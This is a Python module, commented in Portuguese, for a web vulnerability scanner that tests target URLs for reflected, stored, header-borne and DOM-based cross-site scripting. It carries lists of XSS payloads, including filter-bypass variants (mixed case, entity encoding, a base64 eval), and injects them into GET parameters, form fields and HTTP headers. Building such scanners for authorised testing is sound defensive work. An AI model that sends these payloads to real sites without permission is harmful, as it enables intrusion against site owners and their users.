"""
Módulo: XSS Scanner (Cross-Site Scripting)
============================================
Testa vulnerabilidades XSS nos seguintes contextos:
- Reflected XSS (parâmetros GET/POST)
- Stored XSS (formulários)
- DOM-based XSS (análise estática)
- XSS em headers HTTP (User-Agent, Referer, etc.)
"""

import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from bs4 import BeautifulSoup
from rich.console import Console

console = Console()

# ──────────────────────────────────────────
# Payloads XSS
# ──────────────────────────────────────────

# Payloads básicos para detectar reflexão
BASIC_XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "'\"><script>alert(1)</script>",
    "<body onload=alert(1)>",
    "javascript:alert(1)",
    "<iframe src=javascript:alert(1)>",
    "\"><img src=x onerror=alert(1)>",
    "';alert(1)//",
    "</script><script>alert(1)</script>",
]

# Payloads avançados com bypass de filtros
ADVANCED_XSS_PAYLOADS = [
    # Bypass de filtros de aspas
    "<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>",
    # Bypass baseado em case
    "<ScRiPt>alert(1)</sCrIpT>",
    # Payload com codificação
    "<script>eval(atob('YWxlcnQoMSk='))</script>",
    # SVG namespace
    "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>",
    # Template literals
    r"`<script>alert`1`</script>`",
    # Event handlers
    "<input autofocus onfocus=alert(1)>",
    "<select autofocus onfocus=alert(1)>",
    "<textarea autofocus onfocus=alert(1)>",
    # CSS-based
    "<style>@keyframes x{}</style><div style=\"animation-name:x\" onanimationstart=\"alert(1)\">",
    # HTML5 tags
    "<details open ontoggle=alert(1)>",
    "<video src autoplay onerror=alert(1)>",
]

# Token único para rastrear reflexão na resposta
REFLECTION_MARKER = "XSSTEST12345"


class XSSScanner:
    """
    Scanner de Cross-Site Scripting (XSS).
    Detecta XSS refletido, armazenado e baseado em DOM.
    """

    def __init__(self, target_url: str, timeout: int = 10):
        self.target_url = target_url
        self.timeout = timeout
        self.vulnerabilities = []
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (compatible; SecurityScanner/1.0)"
        })

    def run(self) -> dict:
        """Executa todos os testes XSS."""
        console.print("\n[bold cyan]═══ MÓDULO: XSS SCANNER ═══[/bold cyan]")
        results = {"vulnerabilities": [], "tested": 0, "reflected_params": []}

        # ── 1. Verifica parâmetros GET
        url_params = self._extract_url_params()
        if url_params:
            console.print(f"\n[yellow]▶ Testando reflexão em {len(url_params)} parâmetro(s) GET...[/yellow]")
            for param in url_params:
                reflected = self._test_reflection(param)
                if reflected:
                    results["reflected_params"].append(param["name"])
                    self._test_xss_payloads(param, method="GET")
                results["tested"] += 1

        # ── 2. Extrai e testa formulários
        forms = self._extract_forms()
        if forms:
            console.print(f"\n[yellow]▶ Testando XSS em {len(forms)} formulário(s)...[/yellow]")
            for form in forms:
                for field in form.get("inputs", []):
                    self._test_xss_payloads(field, method=form["method"], form=form)
                    results["tested"] += 1

        # ── 3. XSS via headers
        console.print("\n[yellow]▶ Testando XSS via Headers HTTP...[/yellow]")
        self._test_header_xss(results)

        # ── 4. DOM-based XSS (análise estática)
        console.print("\n[yellow]▶ Analisando DOM-based XSS...[/yellow]")
        self._check_dom_xss(results)

        results["vulnerabilities"] = self.vulnerabilities
        results["total_vulns"] = len(self.vulnerabilities)

        if self.vulnerabilities:
            console.print(f"\n  [red]⚠ {len(self.vulnerabilities)} vulnerabilidade(s) XSS encontrada(s)![/red]")
        else:
            console.print("\n  [green]✔ Nenhuma vulnerabilidade XSS detectada nos testes realizados[/green]")

        return results

    def _extract_url_params(self) -> list:
        """Extrai parâmetros GET da URL."""
        parsed = urlparse(self.target_url)
        params = parse_qs(parsed.query)
        return [{"name": k, "value": v[0], "url": self.target_url} for k, v in params.items()]

    def _extract_forms(self) -> list:
        """Extrai formulários da página."""
        forms = []
        try:
            response = self.session.get(self.target_url, timeout=self.timeout)
            soup = BeautifulSoup(response.text, "html.parser")

            for form in soup.find_all("form"):
                form_data = {
                    "action": form.get("action", self.target_url),
                    "method": form.get("method", "GET").upper(),
                    "inputs": []
                }
                for inp in form.find_all(["input", "textarea"]):
                    name = inp.get("name")
                    itype = inp.get("type", "text")
                    if name and itype not in ["submit", "button", "hidden"]:
                        form_data["inputs"].append({
                            "name": name,
                            "value": "test",
                            "url": form_data["action"]
                        })
                if form_data["inputs"]:
                    forms.append(form_data)
        except requests.RequestException as e:
            console.print(f"  [dim]Erro ao extrair formulários: {e}[/dim]")
        return forms

    def _test_reflection(self, param: dict) -> bool:
        """
        Testa se o valor do parâmetro é refletido na resposta.
        Parâmetros que refletem o valor são candidatos a XSS.
        """
        try:
            parsed = urlparse(param["url"])
            query_params = parse_qs(parsed.query)
            query_params[param["name"]] = [REFLECTION_MARKER]
            new_query = urlencode(query_params, doseq=True)
            test_url = urlunparse(parsed._replace(query=new_query))

            response = self.session.get(test_url, timeout=self.timeout)
            if REFLECTION_MARKER in response.text:
                console.print(
                    f"  [yellow]⚠ Parâmetro refletido: '{param['name']}' - potencial XSS[/yellow]"
                )
                return True
        except requests.RequestException:
            pass
        return False

    def _test_xss_payloads(self, param: dict, method: str = "GET", form: dict = None):
        """Injeta payloads XSS e verifica reflexão não-escapada na resposta."""
        param_name = param["name"]
        base_url = param.get("url", self.target_url)

        all_payloads = BASIC_XSS_PAYLOADS + ADVANCED_XSS_PAYLOADS

        for payload in all_payloads:
            try:
                if method == "GET":
                    parsed = urlparse(base_url)
                    query_params = parse_qs(parsed.query)
                    query_params[param_name] = [payload]
                    new_query = urlencode(query_params, doseq=True)
                    test_url = urlunparse(parsed._replace(query=new_query))
                    response = self.session.get(test_url, timeout=self.timeout)
                else:
                    data = {inp["name"]: inp.get("value", "test") for inp in form.get("inputs", [])}
                    data[param_name] = payload
                    response = self.session.post(base_url, data=data, timeout=self.timeout)
                    test_url = base_url

                # Verifica se o payload aparece sem escape no HTML
                response_text = response.text

                # Checa por reflexão direta (sem encoding HTML)
                payload_reflected = payload in response_text
                # Checa se a tag script está no DOM
                soup = BeautifulSoup(response_text, "html.parser")
                has_script = any(
                    "alert" in str(tag) for tag in soup.find_all("script")
                )
                has_onerror = any(
                    "onerror" in str(tag) or "onload" in str(tag)
                    for tag in soup.find_all(True)
                )

                if payload_reflected and (has_script or has_onerror or "<script>" in response_text.lower()):
                    vuln = {
                        "type": "XSS (Reflected)",
                        "severity": "HIGH",
                        "parameter": param_name,
                        "payload": payload,
                        "method": method,
                        "url": test_url,
                        "description": f"XSS refletido no parâmetro '{param_name}'"
                    }
                    if vuln not in self.vulnerabilities:
                        self.vulnerabilities.append(vuln)
                        console.print(
                            f"  [red]⚠ XSS Refletido em '{param_name}': {payload[:50]}[/red]"
                        )
                    break  # Encontrou uma vulnerabilidade, para os testes nesse parâmetro

            except requests.RequestException:
                pass

    def _test_header_xss(self, results: dict):
        """Testa XSS injetado via headers HTTP (User-Agent, Referer, etc.)."""
        headers_to_test = {
            "User-Agent": "<script>alert(1)</script>",
            "Referer": "<script>alert(1)</script>",
            "X-Forwarded-For": "<script>alert(1)</script>",
        }

        try:
            for header, payload in headers_to_test.items():
                custom_headers = {"User-Agent": "Mozilla/5.0"}
                custom_headers[header] = payload
                response = self.session.get(
                    self.target_url,
                    headers=custom_headers,
                    timeout=self.timeout
                )

                # Verifica se o payload foi refletido na resposta
                if payload in response.text or "<script>" in response.text:
                    vuln = {
                        "type": "XSS (Via Header)",
                        "severity": "MEDIUM",
                        "header": header,
                        "payload": payload,
                        "description": f"XSS via header '{header}'"
                    }
                    self.vulnerabilities.append(vuln)
                    console.print(f"  [red]⚠ XSS via header '{header}'[/red]")
                else:
                    console.print(f"  [dim]Header '{header}': não vulnerável[/dim]")

        except requests.RequestException as e:
            console.print(f"  [dim]Erro ao testar headers: {e}[/dim]")

    def _check_dom_xss(self, results: dict):
        """
        Análise estática do JavaScript para detectar sink functions
        que podem causar DOM-based XSS.
        """
        # Sinks de DOM XSS que podem executar código
        dom_sinks = [
            "document.write",
            "document.writeln",
            "innerHTML",
            "outerHTML",
            "insertAdjacentHTML",
            "eval(",
            "setTimeout(",
            "setInterval(",
            "location.href",
            "location.replace",
            "document.URL",
            "document.location",
        ]

        # Sources comuns de dados controlados pelo usuário
        dom_sources = [
            "location.search",
            "location.hash",
            "location.href",
            "document.referrer",
            "window.name",
        ]

        dom_vulns = []

        try:
            response = self.session.get(self.target_url, timeout=self.timeout)
            soup = BeautifulSoup(response.text, "html.parser")

            # Analisa todos os scripts inline
            for script in soup.find_all("script"):
                if not script.get("src"):
                    script_content = script.string or ""
                    found_sources = [s for s in dom_sources if s in script_content]
                    found_sinks = [s for s in dom_sinks if s in script_content]

                    if found_sources and found_sinks:
                        dom_vulns.append({
                            "type": "DOM-based XSS (Possível)",
                            "severity": "MEDIUM",
                            "sources": found_sources,
                            "sinks": found_sinks,
                            "description": "Script usa dados da URL em funções perigosas"
                        })
                        console.print(
                            f"  [yellow]⚠ Possível DOM XSS: Sources {found_sources} → Sinks {found_sinks}[/yellow]"
                        )

            if not dom_vulns:
                console.print("  [dim]Nenhum padrão DOM XSS óbvio encontrado na análise estática[/dim]")
            else:
                self.vulnerabilities.extend(dom_vulns)

        except requests.RequestException as e:
            console.print(f"  [dim]Erro na análise DOM: {e}[/dim]")
